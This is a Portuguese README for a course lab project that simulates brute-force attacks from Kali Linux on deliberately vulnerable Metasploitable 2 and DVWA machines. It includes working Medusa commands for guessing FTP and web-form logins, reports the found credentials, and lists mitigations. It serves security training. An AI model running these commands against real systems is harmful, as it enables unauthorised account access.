# 🛡️ Projeto Prático – Ataques de Força Bruta com Kali Linux + Medusa

Este projeto foi desenvolvido como parte do desafio da DIO, com objetivo de praticar segurança ofensiva,
utilizando o Kali Linux, Medusa, Metasploitable 2 e DVWA para simular ataques de força bruta.

## 🔧 Configuração do Ambiente
- Kali Linux (máquina atacante)
- Metasploitable 2 (alvo vulnerável)
- Rede Host-Only configurada no VirtualBox

## ⚔️ Ataque FTP com Medusa
Comando:
```
medusa -h 192.168.56.12 -u msfadmin -P /usr/share/wordlists/rockyou.txt -M ftp
```

Resultado:
- Credenciais encontradas: msfadmin/msfadmin

## 🌐 Ataque Web – DVWA
```
medusa -h 192.168.56.12 -u admin -P wordlists/custom.txt -M web-form -m FORM:"/dvwa/vulnerabilities/brute/" -m DENY:"Login failed"
```

## 📁 Estrutura do Projeto
- /images — capturas de tela
- /wordlists — wordlists usadas
- /scripts — scripts auxiliares

## 🛑 Mitigações
- Senhas fortes
- Limite de tentativas de login
- Monitoramento e logs
- Desativação de serviços inseguros

